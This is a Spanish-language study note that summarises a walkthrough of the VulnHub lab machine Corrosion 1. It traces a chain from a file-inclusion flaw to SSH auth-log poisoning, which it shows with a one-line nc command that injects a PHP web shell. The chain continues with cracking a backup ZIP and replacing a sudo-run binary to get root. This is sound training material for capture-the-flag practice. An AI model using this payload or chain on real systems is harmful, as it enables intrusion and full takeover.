---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/corrosion-1,730/"
formato: máquina
leido: 
aliases:
  - VulnHub Corrosion 1
  - Corrosion 1
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-corrosion1

## De qué va

Máquina **Corrosion 1** de VulnHub (Linux, Fácil). Cadena **web → root**: un **LFI** se escala por **log poisoning** de `auth.log`, un ZIP crackeado da el user, y el root es un binario de sudo **reemplazable**.

## Cadena en una línea

`gobuster` → `randylogs.php?file=` **LFI** → **log poisoning** en `/var/log/auth.log` (inyecto PHP en el user SSH vía `nc`, porque el cliente ssh filtra) → RCE → `/var/user_backup.zip` (`zip2john` → crack) → claves SSH + `easysysinfo.c` → SSH user → `sudo easysysinfo` (binario **reemplazable**, sin edición pero sí reemplazo) → escribo mi C, compilo, reemplazo → `sudo` → `root`.

## Foothold — LFI → log poisoning

> **Técnica:** [[MOC - File inclusion]] · [[Path traversal - matriz de referencia]] · [[LFI a RCE - log poisoning]]
>
> 1. `randylogs.php?file=/etc/passwd` → **LFI**.
> 2. **Log poisoning** en `auth.log`: el cliente `ssh` ya no deja meter caracteres raros en el usuario, así que inyecto por `nc`:
>    ```bash
>    echo '<?php system($_GET["cmd"])?>' | nc <ip> 22
>    ```
>    Luego `?file=/var/log/auth.log&cmd=...` ejecuta.
> 3. **Confirma:** reverse shell.

^foothold

## Lateral — ZIP crackeado

> **Técnica:** [[Cracking de hashes - matriz de referencia]] (zip2john) · [[Búsqueda de credenciales en Linux - matriz de referencia]]
>
> 1. `/var/user_backup.zip` → `zip2john` + rockyou → pass. Dentro: claves SSH, una password y `easysysinfo.c`.
> 2. **Confirma:** SSH como el user; `user.txt`.

^lateral

## Root — binario de sudo reemplazable

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Binario de sudo reemplazable]]
>
> 1. `sudo -l` → `/home/randy/tools/easysysinfo` como root. No puedo editarlo, pero sí **reemplazarlo** (permiso en el directorio).
> 2. Escribo `infosec.c` con mi payload, `gcc infosec.c -o easysysinfo`, lo pongo en lugar del original, `sudo /home/randy/tools/easysysinfo`.
> 3. **Confirma:** `id` → root; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[LFI a RCE - log poisoning]] · [[Binario de sudo reemplazable]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-corrosion1`)
- [ ] Candidato a fila de matriz (`[[MOC - File inclusion]]`): **log poisoning vía `nc` al puerto SSH** cuando el cliente ssh sanea el username (comparte idea con [[@htb-trick]] y [[@htb-sniper]]).
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Linux - matriz de referencia]]`): **binario de sudo reemplazable** (no editable pero sí sustituible por permiso en el dir) — comparte con [[@vulnyx-swamp]] método 2.

## Notas

El log poisoning tiene una vuelta útil: como el cliente `ssh` ya no deja usernames con `<?php`, se inyecta el payload **directo por `nc`** al puerto 22. El root es la variante "binario de sudo que no podés editar pero **sí reemplazar**" porque sos dueño del directorio.
